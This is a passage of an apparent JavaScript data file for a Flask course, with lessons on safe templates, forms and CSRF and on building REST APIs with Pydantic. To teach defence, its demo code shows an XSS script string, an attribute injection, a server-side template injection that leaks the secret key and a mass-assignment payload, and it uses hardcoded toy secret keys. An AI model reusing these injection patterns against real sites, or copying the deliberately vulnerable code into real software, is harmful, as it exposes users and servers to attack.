          "A frontend of its own pays off when the page behaves like a program: moving things around, working offline, or when a phone app needs the same API anyway. Then Flask returns JSON, and the next lesson is about that. Both can live side by side in one app. Speed is seldom the reason: Jinja compiles templates to Python code and keeps them, so filling a page takes well under a millisecond in most cases. What takes time are the queries that a template starts by `loan.member.name` in a loop."],
      c: ["key","Forms and lists: templates, perhaps with HTMX. A page like a program: an API and JavaScript."], on: ["tpl"], o: {"mem":{"l":"Templates or JavaScript","c":["50 loans, {{ loan.member.name }} in the loop","one query per row","51 queries, the template is not to blame"],"hl":[2]}},
      f: [["tpl","mem","good","one query per row"]], note: "return render_template(\"tools/_card.html\", tool=tool)   # for HTMX", m: ["50 loans, {{ loan.member.name }} in the loop","one query per row","51 queries, the template is not to blame"] },
    { tag: "INTERVIEW", n: "Three attacks", h: "How do you tell XSS, SSTI and CSRF apart?", 
      p: ["Ask each time: whose computer runs what? With **XSS** the browser of a *visitor* runs foreign script code, because your page contained input as markup. The remedy is escaping, and in addition a header `Content-Security-Policy` that forbids scripts written into the page. With **SSTI** *your server* carries out input, because it became part of a template. The remedy is to pass values. With **CSRF** no foreign code runs on your side at all: a foreign page only makes the browser send a genuine request. The remedy is the token.",
          "Interviewers like the follow-up: *does the token help against XSS?* No, the other way round: a script that runs inside your page can read the token and send any form. So one XSS hole makes the CSRF protection worthless. *Does HttpOnly help?* It keeps scripts from reading the session cookie, but the script can still send requests from the page itself. *Does HTTPS help?* Against listening in, yes, against none of these three. Whoever can explain this order has understood the subject."],
      c: ["key","XSS: the visitor’s browser. SSTI: your server. CSRF: a genuine request with a foreign will behind it."], on: ["esc"], o: {"mem":{"l":"Three attacks","c":["an XSS hole on the page","the script reads the hidden token","the CSRF check lets it through"],"hl":[2]}},
      f: [["esc","mem","good","the script reads the hidden token"]], note: "Content-Security-Policy: script-src 'self'", m: ["an XSS hole on the page","the script reads the hidden token","the CSRF check lets it through"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Text goes into templates as a value, and Jinja escapes it, if the file ends with `.html`. Quotes around attributes, `tojson` in scripts, no `|safe` for foreign text, no template made from input. Pages inherit from a base, pieces are included, macros take parameters. A form is checked on the server, shown again with its mistakes, and after success comes a redirect. A CSRF token protects everything that changes something and relies on a cookie.",
          "The tool `<script>` now stands in the list as a harmless line of text. Whoever forgets the deposit gets the form back with a message, and the page with the competition gets a 400. The volunteers like the site so much that somebody wants to write an app for the phone. It needs no HTML, but data: tools as JSON, errors that a program can read, and an address that does not change next month. How Flask becomes a good API is the subject of the next lesson."],
      c: ["key","Escape, check, redirect, token."], on: ["form"], o: {"mem":{"l":"The rules","c":["<script> as a name, empty deposit, foreign form","escape, validate, compare token","text, message, 400"],"hl":[2]}},
      f: [["form","mem","good","escape, validate, compare token"]], note: "validate → store → flash → redirect 303", m: ["<script> as a name, empty deposit, foreign form","escape, validate, compare token","text, message, 400"] },
  ],
  code: { title: 'PYTHON', name: "escaping.py", lib: "Flask 3.1", src: `from flask import Flask, render_template, render_template_string as from_text
from jinja2 import DictLoader, StrictUndefined, UndefinedError
from markupsafe import Markup

app = Flask("tools", static_folder=None)
app.secret_key = "s3cret"
app.jinja_loader = DictLoader({
    "base.html": "<title>{% block title %}Library{% endblock %}</title>{% block body %}{% endblock %}",
    "show.html": """{% extends "base.html" %}{% from "_forms.html" import field %}
{%- block title %}{{ tool }} · {{ super() }}{% endblock %} (this text is lost)
{%- block body %}<h1>{{ tool }}</h1>{{ field("deposit", 5) }}{% endblock %}""",
    "_forms.html": '{% macro field(name, value) %}<input name="{{ name }}" value="{{ value }}">{% endmacro %}',
    "mail.html.j2": "Hello {{ tool }}"})
evil = "<script>steal()</script>"

with app.test_request_context():
    print(render_template("show.html", tool=evil))
    print("other file name:", render_template("mail.html.j2", tool=evil))
    print("Markup:         ", Markup("<b>%s</b>") % evil)
    print("no quotes:      ", from_text("<a title={{ x }}>", x="a onclick=evil()"))
    print("in a script:    ", from_text("const t = {{ x|tojson }};", x={"name": evil}))
    name = "{{ config.SECRET_KEY }}"
    print("input as value: ", from_text("Hello {{ name }}", name=name))
    print("input as code:  ", from_text("Hello " + name))
    print("typing error:   ", repr(from_text("{{ titel }}")))
    app.jinja_env.undefined = StrictUndefined
    try: from_text("{{ titel }} ")
    except UndefinedError as why: print("strict:          UndefinedError:", why)`, out: `<title>&lt;script&gt;steal()&lt;/script&gt; · Library</title><h1>&lt;script&gt;steal()&lt;/script&gt;</h1><input name="deposit" value="5">
other file name: Hello <script>steal()</script>
Markup:          <b>&lt;script&gt;steal()&lt;/script&gt;</b>
no quotes:       <a title=a onclick=evil()>
in a script:     const t = {"name": "\\u003cscript\\u003esteal()\\u003c/script\\u003e"};
input as value:  Hello {{ config.SECRET_KEY }}
input as code:   Hello s3cret
typing error:    ''
strict:          UndefinedError: 'titel' is undefined
` },
  codes: [{ title: 'PYTHON', name: "forms.py", lib: "Flask 3.1", src: `import hmac, re, secrets
from flask import Flask, abort, flash, get_flashed_messages, redirect, render_template_string, request, session, url_for

app = Flask("tools")
app.config.update(SECRET_KEY="dev", SESSION_COOKIE_SAMESITE="Lax")
tools = {}

@app.template_global()
def csrf_token():                                     # what Flask-WTF does for you
    return session.setdefault("csrf", secrets.token_urlsafe(16))

@app.before_request
def check_token():
    if request.method in {"POST", "PUT", "PATCH", "DELETE"}:
        sent = request.form.get("csrf_token", "") or request.headers.get("X-CSRFToken", "")
        if not hmac.compare_digest(sent.encode(), session.get("csrf", secrets.token_hex()).encode()): abort(400)

def check(form):
    """Clean values and one message per field."""
    values, errors = {"name": form.get("name", "").strip(), "insured": "insured" in form}, {}
    if not values["name"]: errors["name"] = "Please give the tool a name."
    values["deposit"] = form.get("deposit", type=int)
    if values["deposit"] is None: errors["deposit"] = "Please enter whole euros."
    elif not 0 <= values["deposit"] <= 200: errors["deposit"] = "Between 0 and 200."
    return values, errors

PAGE = """<form method="post"><input type="hidden" name="csrf_token" value="{{ csrf_token() }}">
{% for f in ("name", "deposit") %}<input name="{{ f }}" value="{{ typed[f] }}">{% if f in errors %}<em>{{ errors[f] }}</em>{% endif %}
{% endfor %}</form>"""

@app.route("/tools/new", methods=["GET", "POST"])
def new():
    errors = {}
    if request.method == "POST":
        values, errors = check(request.form)
        if not errors:
            tools[id := len(tools) + 1] = values
            flash(f"{values['name']} added")
            return redirect(url_for("show", id=id), 303)
    return render_template_string(PAGE, typed=request.form, errors=errors), 422 if errors else 200

@app.get("/tools/<int:id>")
def show(id): return f"{tools[id]} {get_flashed_messages()}"

mia = app.test_client()                               # has a cookie of its own, like a browser
token = re.search('value="([^"]+)"', mia.get("/tools/new").text)[1]

answer = mia.post("/tools/new", data={"csrf_token": token, "name": 'Drill "Max"', "deposit": "five"})
print(answer.status_code, *[line for line in answer.text.splitlines() if "deposit" in line or "Max" in line], sep="\\n  ")
answer = mia.post("/tools/new", data={"csrf_token": token, "name": 'Drill "Max"', "deposit": "5"})
print(answer.status_code, answer.location)
print("  ", mia.get(answer.location).text)
print("   reload:", mia.get(answer.location).text)
print("foreign page:", mia.post("/tools/new", data={"name": "x", "deposit": "5"}).status_code, "tools:", len(tools))`, out: `422
  <input name="name" value="Drill &#34;Max&#34;">
  <input name="deposit" value="five"><em>Please enter whole euros.</em>
303 /tools/1
   {'name': 'Drill "Max"', 'insured': False, 'deposit': 5} ['Drill "Max" added']
   reload: {'name': 'Drill "Max"', 'insured': False, 'deposit': 5} []
foreign page: 400 tools: 1
` }, { title: 'PYTHON', name: "with_wtforms.py", norun: true, src: `# forms.py: the same with Flask-WTF 1.3 and WTForms 3.3 (not run here)
from flask_wtf import CSRFProtect, FlaskForm
from wtforms import BooleanField, IntegerField, StringField
from wtforms.validators import InputRequired, Length, NumberRange, ValidationError

csrf = CSRFProtect()                                  # csrf.init_app(app) in the factory

class ToolForm(FlaskForm):
    name = StringField("Name", validators=[InputRequired(), Length(max=80)])
    deposit = IntegerField("Deposit", validators=[InputRequired(), NumberRange(0, 200)])
    insured = BooleanField("Insured")

    def validate_name(self, field):                   # found by its name
        if name_exists(field.data): raise ValidationError("There is already a tool with this name.")

@bp.route("/new", methods=["GET", "POST"])
def new():
    form = ToolForm()
    if form.validate_on_submit():                     # POST, token right, all fields right
        tool = service.add(form.name.data, form.deposit.data, form.insured.data)
        flash(f"{tool.name} added")
        return redirect(url_for(".show", id=tool.id), 303)
    return render_template("tools/new.html", form=form), 422 if form.errors else 200

# templates/tools/new.html
# {% extends "base.html" %}{% from "_forms.html" import row %}
# {% block body %}<form method="post">{{ form.hidden_tag() }}{{ row(form.name) }}{{ row(form.deposit) }}…</form>{% endblock %}
# templates/_forms.html
# {% macro row(field) %}{{ field.label }} {{ field }} {% for e in field.errors %}<em>{{ e }}</em>{% endfor %}{% endmacro %}` }],
  quiz: [["In which template is {{ name }} NOT escaped by Flask?",["show.html","mail.html.j2","logo.svg"],1,"The end of the file name decides, and .j2 is not in the list."],["What do you send after a successful POST?",["The finished page","A redirect with status 303","204"],1,"Then a reload repeats only the GET."],["Why does a hidden token stop CSRF?",["A foreign page can send a form, but cannot read yours","It encrypts the form","Cookies are switched off"],0,"The value is unknown to the attacker."]],
  cheat: ["`{{ value }}` is escaped in `.html`, `.htm`, `.xml`, `.xhtml`, `.svg`; not in `.txt` and `.j2`. `|safe` only for your own text.","Attributes in quotes; data in scripts with `|tojson`; check links; never build a template from input.","`{% extends %}` + `{% block %}` + `{{ super() }}`; `{% include %}` sees everything; a macro only its arguments.","`request.form.get(\"days\", type=int)`: None if it does not fit. Unticked checkbox: key is missing.","Mistake: same form with input and messages, 422. Success: `flash`, `redirect(url_for(…), 303)`.","WTForms: `validate_on_submit()`, `form.x.data`, `form.errors`; numbers with `InputRequired`.","CSRF: `CSRFProtect(app)`, `{{ csrf_token() }}`, header `X-CSRFToken`, cookie `SameSite=Lax`.","GET never changes anything. APIs with a header token need no CSRF check."],
}),
/* == end flask-templates-forms == */
/* == flask-rest-apis == */
'flask-rest-apis': lesson({
  min: 34,
  learn: ["Turn return values into JSON answers with the right status","Read JSON safely and know the difference between 400, 415 and 422","Validate with Pydantic at the edge of the app","Give every error the same form, also those you did not foresee","Describe the API with OpenAPI, generated from the code","Change an API without breaking the phone app"],
  met: ["Input", "Operation", "Result"],
  boxes: [["cli","The client","user","phone app, scripts"],["edge","The edge","filter","read, validate, convert"],["core","The core","gear","rules without HTTP"],["err","Errors","bell","one form for all"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "The phone app", h: "What does a program need instead of pages?", 
      p: ["A volunteer writes a phone app for the tool library. It does not want HTML but data: `GET /api/v1/tools/7` and back comes JSON. The first version takes ten minutes: `return tool.__dict__`. Then the questions arrive. The app shows a deposit of `\"5\"` and calculates `\"5\" + 5`. After a typing error it receives an HTML page with the title “400 Bad Request” and crashes, because it wanted to read JSON. And one day the field `name` is called `title`, and all the phones in the neighbourhood show empty lists.",
          "An API is a **contract**. A person who sees a strange page thinks about it, a program does not. So this lesson has three parts: what goes in is checked with a model, what comes out has a fixed form, errors included, and changes follow rules. Flask brings little for this: it can read and write JSON and knows HTTP errors. The rest is a small layer that you write once, or an extension that does it for you."],
      c: ["key","An API is a contract: input checked, output fixed, errors in one form, changes by rules."], on: ["cli"], o: {"mem":{"l":"The phone app","c":["POST /tools with broken JSON","Flask answers with an HTML page","the app cannot read it"],"hl":[2]}},
      f: [["cli","mem","good","Flask answers with an HTML page"]], note: "GET /api/v1/tools/7   →   {\"id\": 7, \"name\": \"Drill\", \"deposit\": 5}", m: ["POST /tools with broken JSON","Flask answers with an HTML page","the app cannot read it"] },
    { tag: "CONCEPT", n: "The answer", h: "What may a view return?", 
      p: ["A view may return several kinds of things, and Flask makes a response of them. A `dict` or a `list` becomes JSON with the right header. A `str` becomes HTML. With a tuple you add status and headers: `return {\"id\": 8}, 201, {\"Location\": url}`. `jsonify(...)` does the same and is needed only for a single number or text. None is an error 500: *did not return a valid response*. For “done, nothing to say” there is `return \"\", 204`.",
          "The status says how it ended, before anybody reads the body: 200 for a result, 201 with `Location` for something new, 204 without a body, 404 not there, 409 does not fit the present state, 422 content is wrong. Never answer 200 with `{\"error\": …}` in it: caches, monitoring and libraries look only at the status. And do not return `tool.__dict__`. Then every new column in the database appears in the API by itself, the purchase price included. Write down which fields go out."],
      c: ["key","dict or list → JSON; tuple → status and headers. The status tells the truth."], on: ["core"], o: {"mem":{"l":"The answer","c":["return {\"id\": 8}, 201, {\"Location\": \"/api/v1/tools/8\"}","Flask builds the response","201, JSON, Location"],"hl":[2]}},
      f: [["core","mem","good","Flask builds the response"]], note: "return tool_out(tool), 201, {\"Location\": url_for(\".show\", id=tool.id)}", m: ["return {\"id\": 8}, 201, {\"Location\": \"/api/v1/tools/8\"}","Flask builds the response","201, JSON, Location"] },
    { tag: "CONCEPT", n: "JSON comes in", h: "What does `request.get_json()` check?", 
      p: ["Two things, before you see any data. Does the header say `application/json`? If not: 415 *Unsupported Media Type*. Is the text valid JSON? If not: 400. So a client that forgets the header gets an error, although its body looks right; that is the most frequent question of all. With `silent=True` you get None in both cases, which only hides the reason. `force=True` ignores the header; avoid it, since the header also keeps foreign forms out: a browser sends JSON to another site only after a preflight request.",
          "What you get is a Python value, and it need not be a dict! `[]`, `7` and `null` are valid JSON, and `data[\"name\"]` then fails with a TypeError and a 500. So a wrong input by the client looks like a mistake of yours. For the same reason, `data[\"name\"]` with a missing key gives a KeyError and a 500, other than with `request.form`. Both show that reading is not enough. The content has to be checked as a whole, before the first line of your logic."],
      c: ["key","415: wrong header. 400: no valid JSON. And valid JSON can still be a list, a number or null."], on: ["edge"], o: {"mem":{"l":"JSON comes in","c":["body null, header right","request.get_json()","None, and data[\"name\"] is a TypeError: 500"],"hl":[2]}},
      f: [["edge","mem","good","request.get_json()"]], note: "data = request.get_json()   # 415 or 400 by itself", m: ["body null, header right","request.get_json()","None, and data[\"name\"] is a TypeError: 500"] },
    { tag: "SOLUTION", n: "A model at the edge", h: "How do you check everything at once?", 
      p: ["With ten fields, `if` chains get long and forget something. **Pydantic** describes the input as a class: `name: str = Field(min_length=1, max_length=80)`, `deposit: int = Field(ge=0, le=200)`. `ToolIn.model_validate(data)` checks all the fields, converts, and either returns an object with right types or raises a `ValidationError` with the list of **all** mistakes. The client sees them in one answer and not one after another. Whatever the class does not mention does not get through.",
          "Two settings matter. `extra=\"forbid\"` refuses unknown fields, so a typing error such as `depositt` is noticed; the default ignores them silently. `strict=True` refuses `\"5\"` for a number, while the default converts it. Use separate models: `ToolIn` for creating, `ToolPatch` where everything may be missing, `ToolOut` for the answer. For PATCH take `model_dump(exclude_unset=True)`: it tells “not mentioned” from “set to null”. The library `marshmallow` does the same job in older projects."],
      c: ["key","One model per direction. All mistakes at once, right types, nothing unknown."], on: ["edge"], o: {"mem":{"l":"A model at the edge","c":["{\"name\": \"\", \"deposit\": \"300\"}","ToolIn.model_validate(data)","two mistakes in one answer"],"hl":[2]}},
      f: [["edge","mem","good","ToolIn.model_validate(data)"]], note: "tool = ToolIn.model_validate(request.get_json())", m: ["{\"name\": \"\", \"deposit\": \"300\"}","ToolIn.model_validate(data)","two mistakes in one answer"] },
    { tag: "PROBLEM", n: "Too much trust", h: "Why did Ben get a free membership?", 
      p: ["The view for “change my data” was short: `for key, value in data.items(): setattr(member, key, value)`. The app sends name and phone number. Ben sends `{\"phone\": \"…\", \"role\": \"staff\", \"deposit_paid\": true}` with curl. The loop writes everything. This is **mass assignment**, and it happens wherever input is passed on as a whole: `Member(**data)`, `UPDATE` with all the keys, or `populate_obj`. The API never showed the field `role`, but the attacker guesses it from the answer, which contains it.",
          "The input model solves it, since `role` is not in it. A second check is often missing: does this loan **belong** to this person? `GET /loans/41` works, so Ben tries 42 and sees Mia’s loan. The login was checked, the ownership was not; this is number one of the OWASP list for APIs. Put the owner into the query itself, `WHERE id = 42 AND member_id = 5`, and answer 404 if nothing is found. Then the answer does not even reveal that loan 42 exists."],
      c: ["warn","Never pass input on as a whole. And check for each object whether it belongs to this person."], bad: ["edge"], o: {"mem":{"l":"Too much trust","c":["PATCH /me with \"role\": \"staff\"","setattr for every key","Ben is an administrator"],"hl":[2]}},
      f: [["edge","mem","bad","setattr for every key"]], note: "member.phone = patch.phone   # each field by name", m: ["PATCH /me with \"role\": \"staff\"","setattr for every key","Ben is an administrator"] },
    { tag: "CONCEPT", n: "One form for errors", h: "What does an error look like to a program?", 
      p: ["The app has to decide: show the field in red, log in again, or try later? For that it needs a fixed form. **Problem Details**, RFC 9457, describes one: `type`, a stable name for the kind of error; `title`, short and always the same; `status`; `detail`, for this case; and fields of your own, such as `errors` with a list of places and messages. The header is `application/problem+json`. A program decides by `type` and `status`, never by the text, because texts are corrected and translated.",
          "Two rules about the content. Say what the client can do about it: “between 0 and 200” helps, “invalid input” does not. And say nothing about your inside: no traceback, no SQL, no path. Instead, give each answer a **request id** which also stands in the log. The user reads out the id on the phone, and you find the line. For 500 the text is always the same; what really happened stays with you."],
      c: ["key","`type`, `title`, `status`, `detail`, plus `errors`. Programs decide by `type`, never by the text."], on: ["err"], o: {"mem":{"l":"One form for errors","c":["deposit = 300","422, errors: [{\"field\": \"deposit\", \"message\": …}]","the app paints the field red"],"hl":[2]}},
      f: [["err","mem","good","422, errors: [{\"field\": \"deposit\", \"message\": …}]"]], note: "Content-Type: application/problem+json", m: ["deposit = 300","422, errors: [{\"field\": \"deposit\", \"message\": …}]","the app paints the field red"], hub: [["rest","error-format"]] },
    { tag: "SOLUTION", n: "The handlers", h: "How do you catch all errors in one place?", 
      p: ["Three handlers on the app are enough. The first, for `HTTPException`, catches everything that Flask and you raise with `abort`: 404, 405, 415. It has `e.code`, `e.name` and `e.description`. The second, for Pydantic’s `ValidationError`, makes a 422 with the list. The third, for `Exception`, is the net: it logs the traceback and answers with a dull 500. Then no view needs a `try`. Views and rules simply raise, and the form of the answer is decided in one place.",
          "Flask looks for the handler of the **most special** class: first by code, then along the inheritance. So `Exception` does not swallow the 404. For errors of your core, define classes of your own: `class AlreadyLent(Exception)`, with no knowledge of HTTP. A handler maps them to 409. Take care of two things: with HTML pages in the same app, look at the path, `/api/`, before you answer JSON. And the handler for `Exception` also catches your typing errors in tests, so there you want to see the log."],
      c: ["key","Handlers for `HTTPException`, `ValidationError`, your own errors, and `Exception`. Views only raise."], on: ["err"], o: {"mem":{"l":"The handlers","c":["service raises AlreadyLent, five calls deep","errorhandler(AlreadyLent)","409 with problem details"],"hl":[2]}},
      f: [["err","mem","good","errorhandler(AlreadyLent)"]], note: "@app.errorhandler(HTTPException)", m: ["service raises AlreadyLent, five calls deep","errorhandler(AlreadyLent)","409 with problem details"] },
    { tag: "PROBLEM", n: "Dates and money", h: "Why does the app show a date from 1970?", 
      p: ["JSON knows no date, no money and no bytes. Flask’s encoder helps in its own way: a `datetime` becomes `\"Sat, 26 Dec 2026 01:00:00 GMT\"`, the format of HTTP headers, and not ISO 8601 as everybody expects. A naive `datetime` is written as GMT, although it perhaps meant local time. A `Decimal` becomes a string, a `UUID` too, and the keys are sorted by default. All this is decided by `app.json`, a provider that you can replace: a subclass of `DefaultJSONProvider` with its own `default`.",
          "Simpler: let the output model do it. `ToolOut.model_dump(mode=\"json\")` gives ISO dates and leaves only plain values. Then a second reader of the code sees in one class what goes out. For money send whole cents, `\"deposit_cents\": 500`, or a string, never a float. For times always send UTC with a `Z` and let the phone convert. Name the fields in one style, and never change the type of a field, `5` today and `\"5\"` tomorrow."],
      c: ["warn","Flask writes dates as HTTP dates. Use ISO 8601 in UTC, and cents instead of floats."], bad: ["core"], o: {"mem":{"l":"Dates and money","c":["{\"due\": datetime(2026, 12, 26, tzinfo=UTC)}","app.json","\"Sat, 26 Dec 2026 00:00:00 GMT\""],"hl":[2]}},
      f: [["core","mem","bad","app.json"]], note: "due.isoformat()   # 2026-12-26T00:00:00+00:00", m: ["{\"due\": datetime(2026, 12, 26, tzinfo=UTC)}","app.json","\"Sat, 26 Dec 2026 00:00:00 GMT\""] },
    { tag: "CONCEPT", n: "OpenAPI", h: "Who writes the documentation?", 
      p: ["The volunteer keeps asking: which fields, which errors? A page in the wiki is wrong after two weeks. **OpenAPI** is a JSON file that describes every address: parameters, models for input and output, errors, login. From it come a page to try things out (Swagger UI, Redoc), clients for Kotlin or TypeScript, and tests that compare the API with its description. FastAPI makes this file by itself. In Flask you choose an extension that reads your models and routes.",
          "**APIFlask** is Flask with decorators, `@app.input(ToolIn)` and `@app.output(ToolOut)`. **flask-smorest** works with blueprints and marshmallow. **SpecTree** adds to an existing app: `@spec.validate(json=ToolIn, resp=…)` with Pydantic. All three check the input with the same class that stands in the description, so the two cannot drift apart. That is the point: whoever writes the file by hand has two truths. Commit the finished file too, then a review shows each change of the contract as a difference."],
      c: ["key","One model checks and documents. The OpenAPI file belongs into the repository, so that changes are seen."], on: ["cli"], o: {"mem":{"l":"OpenAPI","c":["deposit: le=200 → le=300","the model changes the check and openapi.json","one line in the review"],"hl":[2]}},
      f: [["cli","mem","good","the model changes the check and openapi.json"]], note: "@bp.post(\"/tools\")  @spec.validate(json=ToolIn, resp=Response(HTTP_201=ToolOut))", m: ["deposit: le=200 → le=300","the model changes the check and openapi.json","one line in the review"], hub: [["rest","openapi"]] },
    { tag: "CONCEPT", n: "Changes", h: "What may you change without asking?", 
      p: ["The old phone app will be used for two more years. **Allowed** at any time: a new address, a new optional input field, a new field in the answer. For this clients must ignore unknown fields, so write it into the documentation. **Forbidden**: remove or rename a field, change its type, make an optional input compulsory, use a status for something else. If it must be, a new version comes alongside: `/api/v2`. With blueprints that is easy: `api_v1` and `api_v2`, both calling the same core.",
          "Version 2 contains only what differs. The two models `ToolOutV1` and `ToolOutV2` are filled from the same object, and the rules of lending exist once. Announce the end of version 1: the headers `Deprecation` and `Sunset` tell the date, and a counter per version tells who still uses it. A trick for renaming without a new version: send **both** fields for a while, `name` and `title`, and remove the old one when nobody asks for it any more."],
      c: ["key","Adding is free, removing and renaming needs a new version. Versions differ in models, not in rules."], on: ["cli"], o: {"mem":{"l":"Changes","c":["name is to be called title","send both, count old apps, then remove","no phone breaks"],"hl":[2]}},
      f: [["cli","mem","good","send both, count old apps, then remove"]], note: "app.register_blueprint(api_v1, url_prefix=\"/api/v1\")", m: ["name is to be called title","send both, count old apps, then remove","no phone breaks"], hub: [["rest","versioning"]] },
    { tag: "TRADE-OFF", n: "Flask or FastAPI", h: "Would you build this API with Flask today?", 
      p: ["Be honest: for a new API that only speaks JSON, FastAPI gives you validation, OpenAPI and async without extensions. In Flask you put the same together yourself. But that is no reason to rewrite. A Flask app with 80 pages gets its API most cheaply as one more blueprint, with the same models, the same login and the same tests. Django with its REST framework or Ninja fits when the admin is there already. The speed of the framework hardly matters: most of the time goes into queries.",
          "What moves over easily is what does not know the framework: Pydantic models and the core. What is stuck are the views with `request`, `g` and the extensions. So keep them thin, and a change stays possible, even step by step: the proxy sends `/api/v2` to a new service, and the rest stays. In an interview, do not say which framework is “better”. Say what the team has, what the clients need, and what it would cost to maintain two."],
      c: ["key","New and only JSON: FastAPI. An existing Flask app: a blueprint with Pydantic. Keep the core free of both."], on: ["core"], o: {"mem":{"l":"Flask or FastAPI","c":["Flask site with 80 pages needs 12 JSON addresses","one more blueprint","a week, not a rewrite"],"hl":[2]}},
      f: [["core","mem","good","one more blueprint"]], note: "core/lending.py   # imports neither flask nor fastapi", m: ["Flask site with 80 pages needs 12 JSON addresses","one more blueprint","a week, not a rewrite"] },
    { tag: "INTERVIEW", n: "Which status?", h: "How do you answer the status questions?", 
      p: ["They come in quick succession. *Broken JSON?* 400. *Valid JSON, deposit is minus 5?* 422; many APIs use 400 for both, which is fine as long as it is the same everywhere. *Not logged in?* 401, with the oddly named title Unauthorized. *Logged in, but not allowed?* 403, or 404 if the existence itself is secret. *The drill is already lent?* 409, for the request is right and the state is not. *Too many requests?* 429 with `Retry-After`. *Database down?* 503.",
          "The follow-up: *what does the client do with it?* 4xx means: do not repeat it unchanged, except 408, 429 and sometimes 409. 5xx means: perhaps later, but carefully with POST. *How do you make a POST repeatable?* With an `Idempotency-Key` that the client creates and the server remembers together with its answer. *PUT or PATCH?* PUT replaces the whole object, PATCH changes the fields mentioned. Whoever connects each number with a reaction of the client leaves a better impression than somebody who knows the list by heart."],
      c: ["key","400 form, 422 content, 401 who, 403 may not, 404 not there, 409 state, 429 slower, 5xx our fault."], on: ["err"], o: {"mem":{"l":"Which status?","c":["lend a drill that is already lent","the request is valid, the state is not","409"],"hl":[2]}},
      f: [["err","mem","good","the request is valid, the state is not"]], note: "raise AlreadyLent(tool_id)   →   409 Conflict", m: ["lend a drill that is already lent","the request is valid, the state is not","409"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Read with `get_json`, check with a model, call the core, answer with a model. The status tells the truth, and errors have one form, made by handlers on the app. Input is never passed on as a whole, and each object is checked for its owner. Dates go out in ISO 8601 and money in cents. The same models feed the OpenAPI file. Adding is allowed, everything else needs a new version. And the core knows nothing about HTTP.",
          "The phone app now paints the wrong field red, says “already lent until Sunday” after a 409, and shows a request id after a 500. The volunteer has generated the client from `openapi.json`. But the list of all tools takes four seconds, because it returns 3,000 rows and asks for the owner of each one. Behind the thin views the database is waiting: who opens the session, who closes it, and how do you deliver page 2? That is the next lesson."],
      c: ["key","Model in, core, model out. One form for errors. Add, do not rename."], on: ["cli"], o: {"mem":{"l":"The rules","c":["POST {\"deposit\": 300}","model → 422 → problem details","the field turns red"],"hl":[2]}},
      f: [["cli","mem","good","model → 422 → problem details"]], note: "get_json → ToolIn → core → ToolOut → 201", m: ["POST {\"deposit\": 300}","model → 422 → problem details","the field turns red"] },
  ],
  code: { title: 'PYTHON', name: "api.py", lib: "Flask 3.1 + Pydantic 2", src: `from datetime import UTC, datetime
from flask import Blueprint, Flask, abort, request, url_for
from pydantic import BaseModel, ConfigDict, Field, ValidationError
from werkzeug.exceptions import HTTPException

# ---- core: knows nothing about HTTP ----
class AlreadyLent(Exception): pass
TOOLS = {7: {"id": 7, "name": "Drill", "deposit": 5, "bought_for": 129, "lent_until": datetime(2026, 12, 27, tzinfo=UTC)}}

def add(name, deposit):
    id = max(TOOLS) + 1
    TOOLS[id] = {"id": id, "name": name, "deposit": deposit, "bought_for": None, "lent_until": None}
    return TOOLS[id]
def lend(id):
    if TOOLS[id]["lent_until"]: raise AlreadyLent(f"already lent until {TOOLS[id]['lent_until']:%A}")

# ---- the contract ----
class ToolIn(BaseModel):
    model_config = ConfigDict(extra="forbid")
    name: str = Field(min_length=1, max_length=80)
    deposit: int = Field(ge=0, le=200)

class ToolOut(BaseModel):                                      # bought_for is not mentioned, so it stays inside
    id: int
    name: str
    deposit: int
    lent_until: datetime | None

def out(tool): return ToolOut(**tool).model_dump(mode="json")

# ---- the edge ----
api = Blueprint("api", __name__, url_prefix="/api/v1")

@api.get("/tools/<int:id>")
def show(id): return out(TOOLS.get(id) or abort(404, "There is no such tool."))

@api.post("/tools")
def create():
    tool = add(**ToolIn.model_validate(request.get_json()).model_dump())
    return out(tool), 201, {"Location": url_for(".show", id=tool["id"])}

@api.post("/tools/<int:id>/loans")
def borrow(id): lend(id); return "", 204

@api.get("/broken")
def broken(): return {}["secret detail"]

# ---- one form for all errors ----
def problem(status, title, detail, **more):
    return {"title": title, "status": status, "detail": detail, **more}, status, {"Content-Type": "application/problem+json"}

def create_app():
    app = Flask("tools")
    app.logger.disabled = True
    app.register_blueprint(api)
    @app.errorhandler(HTTPException)
    def http(e): return problem(e.code, e.name, e.description)
    @app.errorhandler(ValidationError)
    def invalid(e):
        errors = [{"field": ".".join(map(str, x["loc"])), "message": x["msg"]} for x in e.errors()]
        return problem(422, "Invalid input", f"{len(errors)} mistakes", errors=errors)
    @app.errorhandler(AlreadyLent)
    def lent(e): return problem(409, "Already lent", str(e))
    @app.errorhandler(Exception)
    def unexpected(e): return problem(500, "Internal error", "We are looking into it.")      # details only in the log
    return app

client = create_app().test_client()
def show_answer(name, answer):
    data = answer.get_json(silent=True)
    print(f"{name:17} {answer.status_code}", data.get("errors") or data.get("detail") or data if data else answer.location or "")

show_answer("read", client.get("/api/v1/tools/7"))
created = client.post("/api/v1/tools", json={"name": "Saw", "deposit": 3})
show_answer("create", created); print(" " * 21, created.location)
show_answer("two mistakes", client.post("/api/v1/tools", json={"name": "", "deposit": 300}))
show_answer("typing error", client.post("/api/v1/tools", json={"name": "Axe", "deposit": 1, "role": "staff"}))
show_answer("only null", client.post("/api/v1/tools", data="null", content_type="application/json"))
show_answer("no JSON header", client.post("/api/v1/tools", data='{"name": "Axe"}'))
show_answer("state", client.post("/api/v1/tools/7/loans"))
show_answer("not there", client.get("/api/v1/tools/99"))
show_answer("no such address", client.get("/api/v1/tolls"))
show_answer("our mistake", client.get("/api/v1/broken"))`, out: `read              200 {'deposit': 5, 'id': 7, 'lent_until': '2026-12-27T00:00:00Z', 'name': 'Drill'}
create            201 {'deposit': 3, 'id': 8, 'lent_until': None, 'name': 'Saw'}
                      /api/v1/tools/8
two mistakes      422 [{'field': 'name', 'message': 'String should have at least 1 character'}, {'field': 'deposit', 'message': 'Input should be less than or equal to 200'}]
typing error      422 [{'field': 'role', 'message': 'Extra inputs are not permitted'}]
only null         422 [{'field': '', 'message': 'Input should be a valid dictionary or instance of ToolIn'}]
no JSON header    415 Did not attempt to load JSON data because the request Content-Type was not 'application/json'.
state             409 already lent until Sunday
not there         404 There is no such tool.
no such address   404 The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.
our mistake       500 We are looking into it.
` },
